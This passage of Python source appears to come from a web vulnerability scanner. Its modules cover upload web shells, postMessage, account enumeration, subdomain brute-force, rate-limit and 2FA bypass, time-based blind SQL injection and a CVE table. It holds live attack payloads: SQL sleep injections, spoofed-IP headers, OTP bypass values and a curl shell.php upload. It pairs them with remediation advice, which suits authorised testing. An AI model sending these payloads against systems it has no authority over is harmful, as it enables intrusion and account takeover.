                                    _safe_fname + r'[^"\'<>\s,}]*)')
                            url_m = re.search(_pat, body, re.I)
                            shell_url = url_m.group(1) if url_m else None
                            if shell_url and not shell_url.startswith("http"):
                                shell_url = base + ("" if shell_url.startswith("/") else "/") + shell_url

                            confirmed = False
                            if shell_url:
                                try:
                                    rc = rget(shell_url, timeout=5)
                                    if any(x in rc.text for x in
                                           ["WEBSCANPRO_PHP_RCE", "WEBSCANPRO_JSP_RCE",
                                            "WEBSCANPRO_ASPX_RCE", "WEBSCANPRO_HTML_XSS",
                                            "WEBSCANPRO_BYPASS"]):
                                        confirmed = True
                                except Exception:
                                    pass

                            add("file_upload", {
                                "confirmed": confirmed,
                                "severity": "Critical",
                                "title": f"{'CONFIRMED' if confirmed else 'Potential'}: {label} Upload at {path} (field='{field}')",
                                "url": shell_url or ep,
                                "description": (
                                    f"{'CONFIRMED RCE: Web shell executed!' if confirmed else 'Potential:'} "
                                    f"File '{fname}' ({label}) accepted by upload endpoint {path}. "
                                    f"Upload field: '{field}'. Response status: {r.status_code}. "
                                    + (f"Shell accessible at: {shell_url}" if shell_url else "")),
                                "recommendation": (
                                    "1. Whitelist allowed file extensions (jpg, png, pdf only).\n"
                                    "2. Validate file content by magic bytes, not just extension or MIME type.\n"
                                    "3. Store uploads outside web root or in object storage (S3).\n"
                                    "4. Rename files on upload — never use original filename.\n"
                                    "5. Set Content-Disposition: attachment on file serving.\n"
                                    "6. Scan uploads with antivirus (ClamAV).\n"
                                    f"Verify: curl -F '{field}=@shell.php;type=image/jpeg' {ep}"),
                            })
                            if confirmed:
                                vuln(f"FILE UPLOAD RCE CONFIRMED: {label} at {path}", "Critical")
                            else:
                                warn(f"Potential dangerous upload: {label} at {path} (field='{field}')")
                            found = True
                            break
                if found: break
            except Exception:
                pass
        if found: break

    if not found:
        good("No dangerous file upload accepted")
    _module_done("file_upload")


# ═══════════════════════════════════════════════════════════════════
#  MODULE 77 — PostMessage & Browser Storage
# ═══════════════════════════════════════════════════════════════════
def postmessage_scan(url):
    if _module_skip("postmessage"): info("Skipping PostMessage/Storage (already done)"); return
    section("MODULE 77 — PostMessage & BROWSER STORAGE","💬")

    parsed = urlparse(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"

    try:
        r = rget(url, timeout=8)
        html = r.text
        js_sources = []

        # Find JS files
        js_urls = re.findall(r'<script[^>]+src=["\']([^"\']+)["\']', html, re.I)
        for js_url in js_urls[:8]:
            if not js_url.startswith("http"):
                js_url = base + ("" if js_url.startswith("/") else "/") + js_url
            try:
                rj = rget(js_url, timeout=5)
                js_sources.append((js_url, rj.text))
            except Exception:
                pass
        js_sources.append((url, html))

        for js_url, js_code in js_sources:
            # 1. PostMessage without origin check
            if "postMessage" in js_code:
                has_origin_check = bool(re.search(
                    r"""addEventListener\s*\(\s*["']message["'].*?\.origin""", js_code, re.S))
                has_wildcard = "*" in js_code and "postMessage" in js_code

                if has_wildcard and not has_origin_check:
                    add("postmessage", {
                        "confirmed": True,
                        "severity": "High",
                        "title": "Insecure postMessage — Wildcard Origin (*) Without Validation",
                        "url": js_url,
                        "description": (
                            "CONFIRMED: JavaScript uses postMessage with wildcard origin '*' "
                            "and no event.origin validation in message listener. "
                            "Any malicious website can send arbitrary messages to this page, "
                            "potentially manipulating DOM, stealing data, or executing actions."),
                        "recommendation": (
                            "Always validate event.origin in message listeners.\n"
                            "Fix example:\n"
                            "  window.addEventListener('message', function(event) {\n"
                            "    if (event.origin !== 'https://trusted-domain.com') return;\n"
                            "    // process event.data\n"
                            "  });"),
                    })
                elif "postMessage" in js_code and not has_origin_check:
                    add("postmessage", {
                        "confirmed": False,
                        "severity": "Medium",
                        "title": "Potential Insecure postMessage — No Origin Validation",
                        "url": js_url,
                        "description": (
                            "postMessage detected but message listener lacks explicit "
                            "event.origin validation. Manual review recommended."),
                        "recommendation": "Validate event.origin before processing postMessage data.",
                    })

            # 2. Sensitive data in localStorage
            SENSITIVE_PATTERNS = [
                (r"""localStorage\.setItem\s*\(\s*["'][^"']*(?:token|password|secret|key|auth|session|credential|passwd)[^"']*["']""",
                 "JWT/Auth token stored in localStorage"),
                (r"""localStorage\.setItem\s*\(\s*["'][^"']*(?:credit|card|ssn|password|passwd)[^"']*["']""",
                 "Sensitive PII stored in localStorage"),
                (r"""sessionStorage\.setItem\s*\(\s*["'][^"']*(?:password|secret|key|token)[^"']*["']""",
                 "Secret stored in sessionStorage"),
            ]

            for pattern, label in SENSITIVE_PATTERNS:
                if re.search(pattern, js_code, re.I):
                    add("postmessage", {
                        "confirmed": True,
                        "severity": "High",
                        "title": f"Sensitive Data in Browser Storage — {label}",
                        "url": js_url,
                        "description": (
                            f"CONFIRMED: {label} detected in JavaScript. "
                            "Browser storage (localStorage/sessionStorage) is accessible "
                            "to any JavaScript on the page — an XSS vulnerability would "
                            "allow an attacker to steal these values."),
                        "recommendation": (
                            "Never store tokens, passwords, or sensitive data in localStorage/sessionStorage.\n"
                            "Use HttpOnly, Secure cookies for session tokens instead.\n"
                            "If localStorage is required, encrypt the data first with a server-derived key.\n"
                            "Fix: Replace localStorage.setItem('token', val) with HttpOnly cookie: "
                            "Set-Cookie: token=val; HttpOnly; Secure; SameSite=Strict"),
                    })

            # 3. Cross-origin iframe without sandbox
            if "iframe" in html.lower():
                iframes = re.findall(r'<iframe[^>]+>', html, re.I)
                for iframe in iframes:
                    has_sandbox = "sandbox" in iframe.lower()
                    has_allow_scripts = "allow-scripts" in iframe.lower()
                    src_m = re.search(r'src=["\']([^"\']+)["\']', iframe, re.I)
                    if src_m and not has_sandbox:
                        iframe_src = src_m.group(1)
                        if iframe_src.startswith("http") and parsed.netloc not in iframe_src:
                            add("postmessage", {
                                "confirmed": True,
                                "severity": "Medium",
                                "title": f"Cross-Origin iframe Without sandbox Attribute",
                                "url": url,
                                "description": (
                                    f"CONFIRMED: Cross-origin iframe loading '{iframe_src[:60]}' "
                                    "without sandbox attribute. If the framed content is compromised, "
                                    "it may interact with the parent page via postMessage without restriction."),
                                "recommendation": (
                                    "Add sandbox attribute to cross-origin iframes.\n"
                                    "Fix: <iframe src='...' sandbox='allow-scripts allow-same-origin'></iframe>"),
                            })

    except Exception as e:
        warn(f"PostMessage scan error: {e}")

    _module_done("postmessage")


# ═══════════════════════════════════════════════════════════════════
#  MODULE 78 — Account Enumeration (WSTG-IDNT-04)
# ═══════════════════════════════════════════════════════════════════
def account_enum_scan(url):
    if _module_skip("acct_enum"): info("Skipping Account Enumeration (already done)"); return
    section("MODULE 78 — ACCOUNT ENUMERATION","👤")

    parsed = urlparse(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"

    ENUM_PATHS = {
        "login":    ["/login", "/signin", "/api/login", "/api/auth"],
        "register": ["/register", "/signup", "/api/register", "/api/signup",
                     "/account/register", "/users/new"],
        "forgot":   ["/forgot-password", "/forgot", "/reset-password",
                     "/api/forgot-password", "/api/reset", "/password/reset"],
    }

    # Test usernames: one that likely exists, one that certainly doesn't
    TEST_USERS = {
        "valid_guess":   ["admin", "administrator", "user", "test", "info", "support"],
        "invalid_guess": ["ZZZINVALIDUSERXYZ999", "nosuchuser12345xyz"],
    }

    found = False

    for ep_type, paths in ENUM_PATHS.items():
        for path in paths:
            ep = base + path
            try:
                r0 = rget(ep, timeout=5)
                if r0.status_code == 404: continue
                html = r0.text.lower()
                if "password" not in html and "email" not in html and "user" not in html:
                    continue
            except Exception:
                continue

            good(f"Testing enumeration at: {ep}")

            # Collect responses for valid vs invalid users
            responses_valid   = []
            responses_invalid = []

            field_pairs = [("email","password"),("username","password"),("email","pass")]

            for user_field, pass_field in field_pairs[:2]:
                for valid_user in TEST_USERS["valid_guess"][:3]:
                    try:
                        r = rpost(ep,
                            data={user_field: valid_user, pass_field: "WRONGPASS_ZZZ"},
                            timeout=8, allow_redirects=True, verify=False)
                        responses_valid.append({
                            "user": valid_user,
                            "status": r.status_code,
                            "body": r.text[:500],
                            "size": len(r.content),
                        })
                    except Exception:
                        pass
                    time.sleep(0.3)

                for invalid_user in TEST_USERS["invalid_guess"]:
                    try:
                        r = rpost(ep,
                            data={user_field: invalid_user, pass_field: "WRONGPASS_ZZZ"},
                            timeout=8, allow_redirects=True, verify=False)
                        responses_invalid.append({
                            "user": invalid_user,
                            "status": r.status_code,
                            "body": r.text[:500],
                            "size": len(r.content),
                        })
                    except Exception:
                        pass
                    time.sleep(0.3)

            if not responses_valid or not responses_invalid:
                continue

            # Compare error messages
            valid_msgs   = [r["body"].lower() for r in responses_valid]
            invalid_msgs = [r["body"].lower() for r in responses_invalid]

            # Check for different error text
            VALID_INDICATORS   = ["wrong password", "incorrect password", "password is incorrect",
                                   "invalid password", "account found", "password doesn't match"]
            INVALID_INDICATORS = ["user not found", "account not found", "no account",
                                   "email not registered", "username not found",
                                   "doesn't exist", "not registered"]

            valid_has_valid_indicator   = any(any(ind in m for ind in VALID_INDICATORS)   for m in valid_msgs)
            invalid_has_invalid_indicator = any(any(ind in m for ind in INVALID_INDICATORS) for m in invalid_msgs)

            if valid_has_valid_indicator or invalid_has_invalid_indicator:
                # Different error messages detected
                v_sample = responses_valid[0]["body"][:150].strip() if responses_valid else ""
                i_sample = responses_invalid[0]["body"][:150].strip() if responses_invalid else ""
                add("acct_enum", {
                    "confirmed": True,
                    "severity": "Medium",
                    "title": f"Account Enumeration via {ep_type.title()} Error Message at {path}",
                    "url": ep,
                    "description": (
                        f"CONFIRMED: Different error messages for valid vs invalid usernames at {path}. "
                        f"Valid user response: '{v_sample}' "
                        f"Invalid user response: '{i_sample}' "
                        "An attacker can identify valid usernames before launching targeted brute-force."),
                    "recommendation": (
                        "Return identical error messages for both valid and invalid usernames.\n"
                        "Fix example:\n"
                        "  // Always return the same message:\n"
                        "  return res.status(401).json({error: 'Invalid credentials'});\n"
                        "  // Never return: 'User not found' or 'Wrong password' separately.\n"
                        "Also implement account lockout and CAPTCHA after 5 failures.\n"
                        f"Test with: curl -X POST {ep} -d 'username=admin&password=wrong'"),
                })
                vuln(f"Account enumeration at {path} ({ep_type})", "Medium")
                found = True
                continue

            # Check for response size difference
            if responses_valid and responses_invalid:
                avg_valid   = sum(r["size"] for r in responses_valid) / len(responses_valid)
                avg_invalid = sum(r["size"] for r in responses_invalid) / len(responses_invalid)
                if abs(avg_valid - avg_invalid) > 100:
                    add("acct_enum", {
                        "confirmed": True,
                        "severity": "Medium",
                        "title": f"Account Enumeration via Response Size at {path}",
                        "url": ep,
                        "description": (
                            f"CONFIRMED: Response size differs for valid ({avg_valid:.0f}B) "
                            f"vs invalid ({avg_invalid:.0f}B) usernames at {path}. "
                            "Even without different text, size difference reveals valid usernames."),
                        "recommendation": (
                            "Pad responses to equal size or use identical templates "
                            "for both valid and invalid user error responses."),
                    })
                    found = True

    if not found:
        good("No account enumeration vulnerability detected")
    _module_done("acct_enum")


# ═══════════════════════════════════════════════════════════════════
# WebScan Pro v13.0 — NEW MODULES & FEATURES
# ═══════════════════════════════════════════════════════════════════

# ═══ MODULE 93 — DEEP SUBDOMAIN BRUTE-FORCE (v13.0) ════════════════
def deep_subdomain_bruteforce(url):
    """MODULE 93 — Deep subdomain brute-force with extended wordlist."""
    if _module_skip("deep_subdomain"):
        info("Skipping Deep Subdomain Brute-Force (already done)"); return
    section("MODULE 93 — DEEP SUBDOMAIN BRUTE-FORCE","🔍")

    parsed = _up(url)
    domain = parsed.netloc or parsed.path
    domain = re.sub(r'^www\.', '', domain.split(':')[0])

    # Extended wordlist — common subdomains used in real environments
    wordlist = [
        "www","mail","remote","blog","webmail","server","ns1","ns2","smtp","secure",
        "vpn","m","shop","ftp","mail2","test","portal","admin","host","api","dev",
        "staging","beta","app","mobile","cdn","static","media","assets","img","images",
        "video","download","files","docs","help","support","forum","wiki","news",
        "login","auth","sso","oauth","id","accounts","user","users","profile",
        "dashboard","panel","cp","cpanel","whm","plesk","webmin","phpmyadmin",
        "db","database","mysql","postgres","redis","mongo","elastic","kafka",
        "git","gitlab","github","jenkins","ci","cd","build","deploy","devops",
        "k8s","kubernetes","docker","rancher","grafana","kibana","prometheus",
        "monitor","metrics","logs","trace","alert","status","health","ping",
        "api2","api3","v1","v2","v3","internal","private","intranet","local",
        "corp","office","hr","finance","erp","crm","jira","confluence","slack",
        "zoom","meet","calendar","email","smtp","imap","pop","mx","relay",
        "backup","archive","old","legacy","new","next","prod","production","qa",
        "uat","preprod","sandbox","demo","preview","review","stage","lab",
        "research","analytics","data","report","reporting","bi","warehouse",
        "storage","s3","bucket","blob","files2","upload","uploads","static2",
        "fw","firewall","proxy","gateway","edge","lb","loadbalancer","haproxy",
        "nginx","apache","iis","tomcat","jboss","wildfly","spring","node",
        "pay","payment","checkout","cart","billing","invoice","subscription",
        "partner","affiliate","client","customer","b2b","b2c","marketplace",
    ]

    found_subs = []
    info(f"Deep Subdomain: testing {len(wordlist)} subdomains against {domain}...")

    def _check_sub(sub):
        fqdn = f"{sub}.{domain}"
        try:
            import dns.resolver as _dr
            answers = _dr.resolve(fqdn, 'A', lifetime=3)
            ips = [str(r) for r in answers]
            return fqdn, ips
        except Exception:
            pass
        # fallback: socket
        try:
            ip = socket.gethostbyname(fqdn)
            return fqdn, [ip]
        except Exception:
            return None, []

    with ThreadPoolExecutor(max_workers=30) as _ex:
        futures = {_ex.submit(_check_sub, sub): sub for sub in wordlist}
        for fut in as_completed(futures):
            try:
                fqdn, ips = fut.result()
                if fqdn and ips:
                    found_subs.append({"subdomain": fqdn, "ips": ips})
                    good(f"  SUBDOMAIN: {fqdn} → {', '.join(ips)}")
                    add("deep_subdomain", {
                        "type": "Deep Subdomain Discovery",
                        "severity": "Info",
                        "subdomain": fqdn,
                        "ips": ips,
                        "url": f"http://{fqdn}",
                        "detail": f"{fqdn} resolves to {', '.join(ips)}",
                        "remediation": "Review all discovered subdomains and ensure unused ones are removed or secured.",
                    })
            except Exception:
                pass

    if found_subs:
        good(f"Deep Subdomain: {len(found_subs)} subdomain(s) discovered")
    else:
        good("Deep Subdomain: No additional subdomains found")
    _module_done("deep_subdomain")


# ═══ MODULE 94 — API RATE LIMIT BYPASS (v13.0) ════════════════════
def api_rate_limit_bypass(url):
    """MODULE 94 — Test rate limit bypass via header manipulation."""
    if _module_skip("rate_bypass"):
        info("Skipping Rate Limit Bypass (already done)"); return
    section("MODULE 94 — API RATE LIMIT BYPASS","⏱")

    headers_to_test = [
        {"X-Forwarded-For": "127.0.0.1"},
        {"X-Real-IP": "127.0.0.1"},
        {"X-Originating-IP": "127.0.0.1"},
        {"X-Remote-IP": "127.0.0.1"},
        {"X-Remote-Addr": "127.0.0.1"},
        {"X-Client-IP": "127.0.0.1"},
        {"X-Host": "127.0.0.1"},
        {"Forwarded": "for=127.0.0.1"},
        {"CF-Connecting-IP": "127.0.0.1"},
        {"True-Client-IP": "127.0.0.1"},
        {"X-Forwarded-For": "0.0.0.0"},
        {"X-Forwarded-For": "localhost"},
        {"X-Originating-IP": "::1"},
        {"X-Custom-IP-Authorization": "127.0.0.1"},
        {"X-ProxyUser-Ip": "127.0.0.1"},
        {"X-Original-URL": "/"},
        {"X-Rewrite-URL": "/"},
        {"X-Override-URL": "/"},
    ]

    found = False
    # Send baseline request
    try:
        base_r = SESSION.get(url, timeout=TIMEOUT, verify=False)
        base_code = base_r.status_code
        base_len  = len(base_r.content)
    except Exception as _e:
        warn(f"Rate Bypass: baseline request failed: {_e}"); _module_done("rate_bypass"); return

    info(f"Rate Bypass: baseline → HTTP {base_code}, {base_len}B")
    info(f"Rate Bypass: testing {len(headers_to_test)} bypass headers...")

    for hdrs in headers_to_test:
        try:
            r = SESSION.get(url, headers=hdrs, timeout=TIMEOUT, verify=False)
            hdr_name = list(hdrs.keys())[0]
            # Detect bypass: 200 when baseline was blocked, or different response
            if base_code in (429, 403, 503) and r.status_code == 200:
                add("rate_bypass", {
                    "type": "Rate Limit Bypass",
                    "severity": "High",
                    "header": hdr_name,
                    "value": hdrs[hdr_name],
                    "url": url,
                    "detail": f"Header '{hdr_name}: {hdrs[hdr_name]}' bypassed rate limiting (HTTP {base_code}→{r.status_code})",
                    "remediation": "Implement server-side rate limiting based on session/token, not IP. Validate and ignore untrusted proxy headers.",
                })
                vuln(f"Rate Limit Bypass via {hdr_name}: {hdrs[hdr_name]}", "High")
                found = True
            # Also flag if header causes unusual response
            elif abs(len(r.content) - base_len) > 500 and r.status_code != base_code:
                add("rate_bypass", {
                    "type": "Rate Limit Bypass (Anomaly)",
                    "severity": "Medium",
                    "header": hdr_name,
                    "value": hdrs[hdr_name],
                    "url": url,
                    "detail": f"Anomalous response with '{hdr_name}': HTTP {r.status_code}, {len(r.content)}B (baseline: {base_code}, {base_len}B)",
                    "remediation": "Remove or validate all proxy/IP headers server-side.",
                })
                vuln(f"Rate Limit Anomaly via {hdr_name}", "Medium")
                found = True
        except Exception:
            pass

    if not found:
        good("Rate Limit Bypass: No bypass vectors found")
    _module_done("rate_bypass")


# ═══ MODULE 95 — 2FA / MFA BYPASS (v13.0) ════════════════════════
def mfa_bypass_scan(url):
    """MODULE 95 — Test 2FA/MFA bypass techniques."""
    if _module_skip("mfa_bypass"):
        info("Skipping 2FA/MFA Bypass (already done)"); return
    section("MODULE 95 — 2FA / MFA BYPASS","🔐")

    parsed = _up(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    found  = False

    # Common 2FA/OTP endpoints
    otp_paths = [
        "/2fa", "/mfa", "/otp", "/verify", "/verify-otp", "/verify-code",
        "/auth/2fa", "/auth/mfa", "/auth/otp", "/auth/verify",
        "/account/2fa", "/account/verify", "/login/2fa", "/login/verify",
        "/api/2fa", "/api/mfa", "/api/otp", "/api/verify",
        "/user/2fa", "/user/verify", "/security/2fa",
    ]

    # Bypass payloads
    bypass_payloads = [
        ("code", "000000"),
        ("code", "111111"),
        ("code", "123456"),
        ("code", ""),
        ("otp", "000000"),
        ("otp", ""),
        ("token", ""),
        ("code", "null"),
        ("code", "undefined"),
        ("code[]", "123456"),    # array bypass
        ("code", "0"),
    ]

    info(f"2FA Bypass: checking {len(otp_paths)} OTP endpoints...")

    for path in otp_paths:
        ep = base + path
        try:
            # First GET to check if endpoint exists
            r = SESSION.get(ep, timeout=TIMEOUT, verify=False)
            if r.status_code not in (200, 302, 405):
                continue
            info(f"  Found 2FA endpoint: {ep} [{r.status_code}]")

            # Try bypass payloads
            for param, val in bypass_payloads:
                try:
                    pr = SESSION.post(ep, data={param: val}, timeout=TIMEOUT,
                                      verify=False, allow_redirects=True)
                    # Signs of success: redirect to dashboard, token in response
                    success_signals = ["dashboard", "home", "profile", "token",
                                       "access_token", "success", "logged in",
                                       "welcome", "account"]
                    resp_text = pr.text.lower()
                    if pr.status_code in (200, 302) and any(s in resp_text for s in success_signals):
                        add("mfa_bypass", {
                            "type": "2FA/MFA Bypass",
                            "severity": "Critical",
                            "url": ep,
                            "payload": f"{param}={val}",
                            "detail": f"Possible 2FA bypass at {ep} with {param}={repr(val)} → HTTP {pr.status_code}",
                            "remediation": (
                                "1. Never trust empty/null OTP values server-side\n"
                                "2. Validate OTP server-side, not client-side\n"
                                "3. Implement OTP expiry (30-60 seconds)\n"
                                "4. Limit OTP attempts to 3-5 before lockout\n"
                                "5. Invalidate OTP after single use"),
                        })
                        vuln(f"2FA Bypass at {ep} [{param}={repr(val)}]", "Critical")
                        found = True
                        break
                except Exception:
                    pass
        except Exception:
            pass

    # Check for response manipulation bypass (OTP in response body)
    info("2FA Bypass: checking if OTP is exposed in API response...")
    for path in ["/api/send-otp", "/api/otp/send", "/api/auth/send-otp", "/auth/send-otp"]:
        try:
            r = SESSION.post(base + path, json={"email": "test@test.com"},
                             timeout=TIMEOUT, verify=False)
            if r.status_code == 200:
                resp_j = r.json() if "json" in r.headers.get("content-type","") else {}
                otp_keys = ["otp", "code", "token", "pin", "secret", "2fa_code"]
                for k in otp_keys:
                    if k in str(resp_j).lower():
                        add("mfa_bypass", {
                            "type": "OTP Exposed in API Response",
                            "severity": "Critical",
                            "url": base + path,
                            "detail": f"OTP/code may be exposed in API response at {base+path}",
                            "remediation": "Never return OTP/code in API response. Send only via SMS/email out-of-band.",
                        })
                        vuln(f"OTP possibly exposed in response at {base+path}", "Critical")
                        found = True
        except Exception:
            pass

    if not found:
        good("2FA/MFA Bypass: No bypass vectors found")
    _module_done("mfa_bypass")


# ═══ MODULE 96 — BLIND SQLI TIME-BASED (v13.0) ════════════════════
def blind_sqli_scan(url):
    """MODULE 96 — Time-based blind SQL injection detection."""
    if _module_skip("blind_sqli"):
        info("Skipping Blind SQLi Time-Based (already done)"); return
    section("MODULE 96 — BLIND SQLI (TIME-BASED)","⏳")

    parsed = _up(url)
    params = parse_qs(parsed.query)
    base   = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
    found  = False

    # Time-based payloads for different DBs
    time_payloads = [
        # MySQL
        ("MySQL",    "' AND SLEEP(5)-- -"),
        ("MySQL",    "' OR SLEEP(5)-- -"),
        ("MySQL",    "1' AND SLEEP(5)-- -"),
        ("MySQL",    "\"; SELECT SLEEP(5)-- -"),
        # PostgreSQL
        ("PostgreSQL","'; SELECT pg_sleep(5)-- -"),
        ("PostgreSQL","' OR pg_sleep(5)-- -"),
        ("PostgreSQL","1; SELECT pg_sleep(5)-- -"),
        # MSSQL
        ("MSSQL",    "'; WAITFOR DELAY '0:0:5'-- -"),
        ("MSSQL",    "1; WAITFOR DELAY '0:0:5'-- -"),
        # Oracle
        ("Oracle",   "' OR 1=1 AND ROWNUM=1 AND 1=(SELECT 1 FROM DUAL WHERE dbms_pipe.receive_message(('a'),5)=1)-- -"),
        # SQLite
        ("SQLite",   "' AND randomblob(500000000)-- -"),
        # Generic
        ("Generic",  "' OR '1'='1' AND SLEEP(5)-- -"),
        ("Generic",  "0'XOR(if(now()=sysdate(),sleep(5),0))XOR'Z"),
    ]

    if not params:
        info("Blind SQLi: No GET parameters found — testing common param names")
        # Inject common param names
        test_params = ["id", "user", "uid", "page", "cat", "item", "search", "q", "s"]
        for pname in test_params:
            for dbname, payload in time_payloads[:4]:
                ep = f"{base}?{pname}=1{_ue(payload)}"
                try:
                    t0 = time.time()
                    SESSION.get(ep, timeout=10, verify=False)
                    elapsed_t = time.time() - t0
                    if elapsed_t >= 4.5:
                        add("blind_sqli", {
                            "type": f"Blind SQLi — Time-Based ({dbname})",
                            "severity": "Critical",
                            "url": ep,
                            "param": pname,
                            "payload": payload,
                            "delay": f"{elapsed_t:.2f}s",
                            "db": dbname,
                            "detail": f"Response delayed {elapsed_t:.2f}s with SLEEP payload on param '{pname}'",
                            "remediation": "Use parameterized queries / prepared statements. Never interpolate user input into SQL.",
                        })
                        vuln(f"Blind SQLi (Time-Based/{dbname}) param={pname} delay={elapsed_t:.2f}s", "Critical")
                        found = True
                        break
                except requests.exceptions.Timeout:
                    # Timeout = likely sleeping = vulnerable
                    add("blind_sqli", {
                        "type": f"Blind SQLi — Time-Based Timeout ({dbname})",
                        "severity": "Critical",
                        "url": ep,
                        "param": pname,
                        "payload": payload,
                        "delay": ">7s (timeout)",
                        "db": dbname,
                        "detail": f"Request timed out with SLEEP payload on param '{pname}' — indicates time-based blind SQLi",
                        "remediation": "Use parameterized queries / prepared statements. Never interpolate user input into SQL.",
                    })
                    vuln(f"Blind SQLi Timeout ({dbname}) param={pname}", "Critical")
                    found = True
                    break
                except Exception:
                    pass
    else:
        info(f"Blind SQLi: testing {len(params)} parameter(s)...")
        for pname in list(params.keys())[:5]:
            for dbname, payload in time_payloads:
                test_params = dict(params)
                test_params[pname] = payload
                ep = base + "?" + "&".join(f"{k}={_ue(v[0])}" for k,v in test_params.items())
                try:
                    t0 = time.time()
                    SESSION.get(ep, timeout=10, verify=False)
                    elapsed_t = time.time() - t0
                    if elapsed_t >= 4.5:
                        add("blind_sqli", {
                            "type": f"Blind SQLi — Time-Based ({dbname})",
                            "severity": "Critical",
                            "url": ep,
                            "param": pname,
                            "payload": payload,
                            "delay": f"{elapsed_t:.2f}s",
                            "db": dbname,
                            "detail": f"Response delayed {elapsed_t:.2f}s with SLEEP payload on param '{pname}'",
                            "remediation": "Use parameterized queries / prepared statements.",
                        })
                        vuln(f"Blind SQLi ({dbname}) param={pname} delay={elapsed_t:.2f}s", "Critical")
                        found = True
                        break
                except requests.exceptions.Timeout:
                    add("blind_sqli", {
                        "type": f"Blind SQLi — Time-Based Timeout ({dbname})",
                        "severity": "Critical",
                        "url": ep,
                        "param": pname,
                        "payload": payload,
                        "delay": ">7s",
                        "db": dbname,
                        "detail": f"Timeout with SLEEP payload on '{pname}'",
                        "remediation": "Use parameterized queries / prepared statements.",
                    })
                    vuln(f"Blind SQLi Timeout ({dbname}) param={pname}", "Critical")
                    found = True
                    break
                except Exception:
                    pass

    if not found:
        good("Blind SQLi: No time-based injection detected")
    _module_done("blind_sqli")


# ═══ MODULE 97 — CVE EXPLOIT CHECK (v13.0) ════════════════════════
def cve_exploit_check(url):
    """MODULE 97 — Match detected technologies against known CVEs."""
    if _module_skip("cve_exploit"):
        info("Skipping CVE Exploit Check (already done)"); return
    section("MODULE 97 — CVE EXPLOIT CHECK","📋")

    # Pull from FINDINGS["tech"] if available
    tech_findings = FINDINGS.get("tech", [])
    if not tech_findings:
        info("CVE Exploit: No technology fingerprints found — run tech detection first")
        _module_done("cve_exploit"); return

    # CVE database — technology → known CVEs with CVSS
    CVE_DB = {
        "apache": [
            {"cve":"CVE-2021-41773","cvss":"9.8","desc":"Path traversal and RCE in Apache 2.4.49",
             "affected":"Apache 2.4.49","fix":"Upgrade to 2.4.51+"},
            {"cve":"CVE-2021-42013","cvss":"10.0","desc":"Path traversal bypass in Apache 2.4.49-2.4.50",
             "affected":"Apache 2.4.49-2.4.50","fix":"Upgrade to 2.4.51+"},
            {"cve":"CVE-2022-31813","cvss":"9.8","desc":"mod_proxy forwarding issue",
             "affected":"Apache 2.4.0-2.4.53","fix":"Upgrade to 2.4.54+"},
        ],
        "nginx": [
            {"cve":"CVE-2021-23017","cvss":"7.7","desc":"1-byte memory overwrite in NGINX resolver",
             "affected":"nginx 0.6.18-1.20.0","fix":"Upgrade to 1.20.1+"},
            {"cve":"CVE-2019-20372","cvss":"5.3","desc":"Memory disclosure via HTTP/2",
             "affected":"nginx 1.17.7+","fix":"Upgrade to 1.17.9+"},
        ],
        "php": [
            {"cve":"CVE-2024-4577","cvss":"9.8","desc":"Argument injection via PHP-CGI on Windows",
             "affected":"PHP <8.3.8, <8.2.20, <8.1.29","fix":"Upgrade PHP"},
            {"cve":"CVE-2021-21705","cvss":"5.3","desc":"SSRF via php-pear",
             "affected":"PHP <7.3.28, <7.4.21, <8.0.8","fix":"Upgrade PHP"},
            {"cve":"CVE-2019-11043","cvss":"9.8","desc":"RCE in PHP-FPM + nginx config",
             "affected":"PHP <7.3.11","fix":"Upgrade PHP + fix nginx config"},
        ],
        "wordpress": [
            {"cve":"CVE-2022-21661","cvss":"7.5","desc":"SQL injection via WP_Query",
             "affected":"WordPress <5.8.3","fix":"Update WordPress core"},
            {"cve":"CVE-2022-21662","cvss":"8.0","desc":"Stored XSS in WordPress",
             "affected":"WordPress <5.8.3","fix":"Update WordPress core"},
            {"cve":"CVE-2023-2745","cvss":"5.4","desc":"Directory traversal in WordPress",
             "affected":"WordPress <6.2.1","fix":"Update to 6.2.1+"},
        ],
        "drupal": [
            {"cve":"CVE-2018-7600","cvss":"9.8","desc":"Drupalgeddon2 — RCE",
             "affected":"Drupal <7.58, <8.3.9, <8.4.6, <8.5.1","fix":"Update Drupal"},
            {"cve":"CVE-2019-6340","cvss":"9.8","desc":"RCE via REST API",
             "affected":"Drupal 8.5.x <8.5.11","fix":"Update Drupal"},
        ],
        "joomla": [
            {"cve":"CVE-2023-23752","cvss":"5.3","desc":"Improper access check to webservice",
             "affected":"Joomla 4.0.0-4.2.7","fix":"Update to 4.2.8+"},
            {"cve":"CVE-2015-8562","cvss":"7.5","desc":"RCE via object injection",
             "affected":"Joomla <3.4.6","fix":"Update Joomla"},
        ],
        "tomcat": [
            {"cve":"CVE-2020-1938","cvss":"9.8","desc":"Ghostcat — AJP file read/RCE",
             "affected":"Tomcat <6.0.54, <7.0.100, <8.5.51, <9.0.31","fix":"Upgrade or disable AJP"},
            {"cve":"CVE-2019-0232","cvss":"8.1","desc":"RCE via CGI Servlet on Windows",
             "affected":"Tomcat <7.0.94, <8.5.40, <9.0.19","fix":"Upgrade Tomcat"},
        ],
        "iis": [
            {"cve":"CVE-2017-7269","cvss":"10.0","desc":"Buffer overflow in WebDAV",
             "affected":"IIS 6.0","fix":"Upgrade to IIS 7.5+"},
            {"cve":"CVE-2021-31166","cvss":"9.8","desc":"HTTP Protocol Stack RCE",
             "affected":"Windows Server 2004/20H2","fix":"Apply KB5003173"},
        ],
        "openssl": [
            {"cve":"CVE-2022-0778","cvss":"7.5","desc":"Infinite loop in BN_mod_sqrt()",
             "affected":"OpenSSL <1.0.2zd, <1.1.1n, <3.0.2","fix":"Upgrade OpenSSL"},
            {"cve":"CVE-2016-0800","cvss":"5.9","desc":"DROWN attack on SSLv2",
             "affected":"OpenSSL with SSLv2 support","fix":"Disable SSLv2"},
        ],
        "jquery": [
            {"cve":"CVE-2019-11358","cvss":"6.1","desc":"Prototype pollution in jQuery.extend()",
             "affected":"jQuery <3.4.0","fix":"Upgrade to 3.4.0+"},
            {"cve":"CVE-2020-11022","cvss":"6.1","desc":"XSS in .html()/.append() methods",
             "affected":"jQuery >=1.2 <3.5.0","fix":"Upgrade to 3.5.0+"},
        ],
        "log4j": [
            {"cve":"CVE-2021-44228","cvss":"10.0","desc":"Log4Shell — JNDI injection RCE",
